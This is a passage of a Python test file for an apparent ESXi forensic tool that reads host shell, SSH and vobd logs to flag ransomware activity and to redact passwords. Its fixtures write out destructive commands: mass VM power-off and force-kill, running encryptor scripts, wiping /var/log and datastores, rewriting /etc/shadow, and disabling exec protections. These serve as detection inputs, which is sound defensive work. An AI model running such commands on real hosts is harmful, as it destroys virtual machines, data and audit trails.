        assert [h["host"] for h in got] == ["esx-01", "esx-02"] and not any(h["findings"] for h in got) and "name 2 hosts" in got[0]["notes"][0] and got[1]["reach"]["shell"][0] == at("10:01")

    def test_the_real_source_of_a_rejected_login(self, tmp_path):
        r = one(tmp_path, auth=[f"{at('10:00')} sshd[1]: Failed password for invalid user x from 203.0.113.9 port 1 ssh2: y from {DB} port 5 ssh2", f"{at('10:00')} sshd[1]: Failed publickey for root from {DB} port 5 ssh2: RSA SHA256:abc",
                                f"{at('10:00')} sshd[1]: Failed password for invalid user {'x' * 900} from {DB} port 5 ssh2"])
        assert [(x["ip"], x["count"]) for x in r["rejected"]] == [(DB, 3)]

    def test_names_of_logs(self, tmp_path):
        d = host(tmp_path, shell=[typed("10:00", "ls")])
        for i, n in enumerate(("shell.log.old", "shell.log-20260502", "shell.log.txt")):
            (d / n).write_text(typed("09:00", f"ls {i}"))
        for n in ("hostd.log.bz2", "shell (1).log", "hostd.log.FRAG-00000"):
            (d / n).write_text("x")
        (d / "auth.log").symlink_to("/nowhere/auth.log")
        r = load(d)[0]
        assert r["command_count"] == 4 and all(any(n in x and "was not read" in x for x in r["notes"]) for n in ("hostd.log.bz2", "shell (1).log", "FRAG-00000", "auth.log is a link"))

    def test_vobd_behind_a_relay_without_a_number(self, tmp_path):
        assert one(tmp_path, vobd=[f"<14>{at('10:00')} esx01 vobd: [GenericCorrelator] 87us: [esx.audit.ssh.enabled] SSH access has been enabled."])["leads"]


class TestTheFinalCheck:
    STOP = typed("10:00", "for i in $(vim-cmd vmsvc/getallvms); do vim-cmd vmsvc/power.off $i; done")

    @pytest.mark.parametrize("cmd", ["/bin/sh /tmp/enc.sh", "/bin/python /tmp/a.py", "cd /tmp && sh encrypt.sh", "python encrypt.py"])
    def test_a_script_through_any_interpreter(self, tmp_path, cmd):
        assert "run" in dict(signs(cmd))
        assert one(tmp_path, shell=[self.STOP, typed("10:01", "esxcli system settings kernel set -s execInstalledOnly -v FALSE"), typed("10:02", cmd)])["findings"]

    @pytest.mark.parametrize("cmd", ["kill -9 $(ps | grep vmx | awk '{print $2}')", "vim-cmd vmsvc/getallvms | awk '{print $1}' | grep -E '[0-9]+' | xargs -n1 vim-cmd vmsvc/power.off",
                                     "esxcli vm process kill --type=force --world-id=$(esxcli vm process list | awk '/World ID/{print $3}')"])
    def test_more_ways_to_stop_them_all(self, tmp_path, cmd):
        assert one(tmp_path, shell=[typed("10:00", cmd), typed("10:01", "/tmp/encrypt"), typed("10:02", "rm -rf /var/log/*.log")])["findings"]

    @pytest.mark.parametrize("cmd", ["rm /var/log/shutdown.log", "esxcli software acceptance set --level=CommunitySupported", "esxcli software vib install -d /vmfs/volumes/ds1/p.zip --no-sig-check"])
    def test_a_community_driver_on_a_patch_night(self, tmp_path, cmd):
        assert not one(tmp_path, shell=[typed("09:59", "chmod +x /vmfs/volumes/ds1/scripts/shutdown.sh"), self.STOP, typed("10:02", cmd)])["findings"]

    def test_two_hosts_with_one_address_are_both_named(self, tmp_path):
        from afa.esxi import relate
        c = {"hosts": [{"host": "A", "ips": [DB], "compromised": True, "attack_start": at("09:00")}, {"host": "B", "ips": [DB]}]}
        x = relate(load(host(tmp_path, auth=[ssh("10:00")])), c)[0]["logins"][0]
        assert x["from"][0].startswith("A, compromised") and x["from"][1] == "B" and "does not decide between them" in x["from"][2]

    @pytest.mark.parametrize("cmd", ["ipmitool -I lanplus -H 192.0.2.9 -U ADMIN -P S3cret chassis status", "vicfg-user -e add -l a -P S3cret", "net ads join -U admin%S3cret", "sed -i 's|^root:[^:]*|root:S3cret|' /etc/shadow",
                                     "echo 'root:$6$S3cret' > /etc/shadow", "curl http://x/" + "a" * 400 + " -u root:S3cret"])
    def test_the_last_secrets(self, cmd):
        assert "S3cret" not in _safe(cmd), _safe(cmd)

    def test_nothing_in_a_folder_of_hosts_is_dropped_silently(self, tmp_path):
        host(tmp_path, "esx-02", shell=[typed("10:00", "ls")])
        top = tmp_path / "esxi"
        (top / "esx-03").mkdir()
        (top / "esx-03" / "esx-03.tgz").write_bytes(b"x")
        for n in ("hostd.log.bz2", "readme.zip"):
            (top / n).write_text("x")
        for loose in (False, True):
            if loose:
                (top / "shell.log").write_text(typed("10:00", "ls"))
            got = load(top)
            said = " ".join(n for h in got for n in h["notes"])
            assert {"esx-02", "esx-03"} <= {h["host"] for h in got} and "hostd.log.bz2" in said and "readme.zip" in said and "esx-03.tgz" in said

    def test_removing_files_from_inside_a_datastore(self):
        assert "destroy" in dict(signs("cd /vmfs/volumes/ds1; rm -rf *")) and not signs("cd /vmfs/volumes/ds1; ls")

    def test_one_host_written_two_ways(self, tmp_path):
        line = typed("10:00", "ls")
        got = one(tmp_path, shell=[line.replace("(14)", "(14) esx-01"), line.replace("(14)", "(14) ESX-01")])
        assert got["command_count"] == 2
        got = load(host(tmp_path, "b", shell=[line.replace("(14)", "(14) esx-01"), line.replace("(14)", "(14) esx-01.corp.example")]))
        assert len(got) == 2 and "may be one host written in two ways" in got[0]["notes"][0]
